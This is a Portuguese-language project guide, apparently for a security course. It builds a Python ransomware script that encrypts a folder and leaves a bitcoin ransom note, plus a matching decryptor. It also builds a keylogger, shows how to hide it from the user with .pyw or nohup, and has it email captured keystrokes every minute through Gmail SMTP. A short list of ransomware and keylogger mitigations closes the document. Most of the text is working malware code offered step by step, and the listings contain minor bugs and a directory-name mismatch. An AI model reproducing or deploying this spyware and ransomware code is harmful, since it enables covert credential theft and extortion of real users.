# Descrição do Projeto Ransomware e Keylogger

Projeto prático utilizando Python, simulando o comportamento de malwares em um ambiente seguro. 
Ransomware Simulado: criar arquivos de teste, implementar um script que criptografa e descriptografa, além de gerar mensagem de “resgate”. 
Keylogger Simulado: programar captura de teclas em arquivo .txt, torná-lo mais furtivo e implementar envio automático por e-mail.
Reflexão sobre Defesa: documentar medidas de prevenção e defesa (antivírus, firewall, sandboxing, conscientização do usuário).

## Criando os Diretórios Necessários

Vamos criar o diretório Malware Ransomware e dentro dele outro diretório chamado teste_files. Dentro do diretório teste_files crie dois arquivos o primeiro chamado Dados_confidenciais.txt e o segundo chamado senhas.txt. Preencha os dois arquivos com alguma informação. Dentro do diretório Malware Ransomware crie um arquivo chamado ransomware.py e outro chamado descriptografar.py.

![imagem](./img/imagem_01.png) 


Vamos instalar a biblioteca `cryptography` usando o comando `pip install cryptography`.


![imagem](./img/imagem_02.png) 


## Criando o Código do Ransomware

Abra um editor de texto e digite o código. Eu utilizo o Visual Studio Code.

```python

from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open (arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. Encontra arquivo para criptografar 
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open ("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço x e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")  

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados")

if __name__=="__main__":
    main()

```

## Execução do Ransomware

Antes de executar o ransomware vamos visualizar como estão os aquivos criados no diretório teste_files.


![imagem](./img/imagem_03.png)
![imagem](./img/imagem_04.png)

Abra o terminal e digite o comando abaixo no diretório Malware Ransomware.

```bash
python ransomware.py

```
![imagem](./img/imagem_05.png)


Vamos visualizar de novo os arquivos no diretório teste_files.


![imagem](./img/imagem_06.png)
![imagem](./img/imagem_07.png)


Os dois arquivos do diretório teste_files foram criptografados. Os dados estão ilegíveis.
Foram criados dois arquivos `LEIA ISSO.txt` e `chave.key` no diretório Malware Ransomware.

![imagem](./img/imagem_08.png)

No arquivo `chave.key` tem a chave para descriptografar os arquivos e no arquivo `LEIA ISSO.txt` tem a mensagem que normalmente aparece em um Ransomware.


![imagem](./img/imagem_09.png)
![imagem](./img/imagem_10.png)


## Descriptografar os Arquivos

Hora de criar o código para descriptografar os arquivos.
Digite o código abaixo no arquivo `descriptografar.py`.


```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)    


def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista
    
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")  

if __name__ == "__main__":
    main()         

```

Abra o terminal no diretório Malware Ransomware e execute o comando abaixo.

```bash
python descriptografar.py

```
![imagem](./img/imagem_11.png)


Os arquivos foram restaurados. Hora de visualizar os arquivos novamente para ver se eles estão legíveis.


![imagem](./img/imagem_12.png)

![imagem](./img/imagem_13.png)


Vimos como criptografar e descriptografar os arquivos em um diretório. É dessa forma que um atacante criptografa os arquivos para pedir dinheiro em troca da chave para descriptografar os arquivos da vítima.

## Criando o Diretório e os Arquivos para o Malware Keylogger 

Crie um diretório chamado `Malware Keylogger` e crie dois arquivos o primeiro chamado `keylogger.py` e o segundo chamado `keylogger_email.py`.


![imagem](./img/imagem_14.png)


Instale a biblioteca pynput usando o comando `pip install pynput`.

```bash
pip install pynput

```


![imagem](./img/imagem_15.png)


## Criando o Keylogger

Abra um editor de texto e digite o código abaixo no arquivo `keylogger.py`.

```python
from pynput import keyboard

#Ignora as teclas digitadas
IGNORAR = {

    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,    
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        # Se for uma tecla normal, mas só escreve se não for None
        if key.char is not None:
            with open("log.txt", "a", encoding="utf-8") as f:
                f.write(key.char)
        else:
            # key.char é None → trata como tecla especial
            raise AttributeError

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


```

Após digitar todo o códico vamos executar o comando `python keylogger.py` no terminal dentro do diretório Malware Keylogger.


```bash
python keylogger.py

```


![imagem](./img/imagem_16.png)

Após executar o comando python keylogger.py digite alguma informção em um editor de texto.

![imagem](./img/imagem_17.png)

Hora de conferir se ele capturou as teclas digitadas e escreveu no arquivo log.txt que foi gerado após executar o keylogger.py.

![imagem](./img/imagem_18.png)


### Tornando o Keylogger Invisível para o Usuário

Se você estiver usando o sistema operacional Windows para deixar o Keylogger invisível para o usuário é necessário apenas mudar a extensão do arquivo de `.py` para `pyw`. Arquivo python com extensão .pyw roda em segundo plano.
No meu caso o sistema operacional é o Pop!_OS para rodar o keylogger em segundo plano digite no terminal `nohup python keylogger.py > /dev/null 2>&1 &`. Mesmo após fechar o terminal o keylogger continua em execução.


### Enviando os Dados Capturados Remotamente

Vamos enviar os dados capturados pelo Keylogger por e-mail.
Hora de criar um e-mail do gmail para realizar os testes.

Após criar o e-mail é necessário fazer algumas configurações no e-mail.
Clique em `Manage your Google Account`.

![imagem](./img/imagem_19.png)

Clique em `Security` em seguida clique em `2-Step Verification` e ative a verificação em duas etapas.


![imagem](./img/imagem_20.png)


Acesse o link https://myaccount.google.com/apppasswords para criar uma senha de app. 

![imagem](./img/imagem_21.png)

A senha de app será utilizada no código python para enviar o e-mail com as teclas capturadas pelo keylogger.


Instale a biblioteca `secure-smtplib` usando o comando `pip install secure-smtplib` no terminal.

```bash
pip install secure-smtplib

```


![imagem](./img/imagem_22.png)

Hora de escrever o código necessário para o keylogger enviar as teclas capturados por e-mail.
Digite o código abaixo no arquivo python keylogger_email.py.


```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇÕES DE E-MAIL
#Digite o e-mail que foi criado para os testes
EMAIL_ORIGEM = ""
#Digite o e-mail que foi criado para os testes
EMAIL_DESTINO = ""
#Digite a senha criada para os testes 
SENHA_EMAIL = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""


    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char if key.char is not None else ''
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            log += f"[{key.name}]"  # Exemplo: [shift], [ctrl], [esc]


#Inicia o keylogger e o envio automático           
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()


```

Vamos executar o keylogger para receber as teclas digitados por e-mail. Execute o keylogger com o comando 
`python keylogger_email.py` no diretório Malware Keylogger.

```bash
python keylogger_email.py

```


![imagem](./img/imagem_23.png)

Digite algum texto no bloco de notas.

![imagem](./img/imagem_24.png)

Verifique se a informação que foi digitada no bloco de notas foi enviada por e-mail.

![imagem](./img/imagem_25.png)

![imagem](./img/imagem_26.png)

![imagem](./img/imagem_27.png)

Podemos ver que as teclas digitadas foram enviadas por e-email.

## Formas de Mitigar Ataques de Ransomware e Keylogger

### Mitigar Ataques de Ransomware

Ter backup dos dados faz com que não seja necessário a chave de criptografia para restaurar os dados criptografados. 
Faça backups offline em HD externo ou em uma nuvem. Faça os backups em mais de uma midia. Teste periodicamente a restauração do backup. Validar o backup é importante para que o backup seja restaurado com sucesso.
Mantenha o Windows, Linux, navegadores, firewall, drivers e softwares atualizados para ficar livre de vulnerabilidades exploradas por ransomwares.
Use antivírus ou EDR com detecção comportamental, proteção contra exploit e bloqueio de scripts maliciosos.
Desabilite macros do Office para arquivos da internet habilite somente quando realmente necessário.
Evite usar conta administrador para tarefas do dia a dia. Use sudo no Linux somente quando necessário.
Filtrar arquivos e links maliciosos em gateway. Bloquear portas usadas por ransomware (como SMB não autenticado).
Usar firewall com inspeção profunda.
Treinar usuários contra Phishing, Links suspeitos, Downloads inseguros.

### Mitigar Ataques de Keyloggers

A maioria dos keyloggers exploram falhas antigas manter o sistema atualizado reduz muito os riscos.
Use soluções com detecção de comportamento interceptação de teclas bloqueio de hooks de teclado e detecção processos ocultos
Evite instalar programas de fontes não confiáveis. No Linux, prefira pacotes oficiais (APT/dpkg/flatpak).
Utilize Two-Factor Authentication (2FA) mesmo que um keylogger capture senhas, o atacante não terá o código 2FA para entrar na conta.
Usar teclados virtuais pode em alguns casos pode reduzir risco contra keyloggers baseados em hooks, mas não protege contra keyloggers de tela ou malware avançado.
Keyloggers geralmente enviam dados para C2. Inspecionar tráfego ajuda a detectar padrões suspeitos. Use sandboxing para isolar programas suspeitos em um ambiente seguro. Permite executar arquivos desconhecidos sem afetar o sistema real.

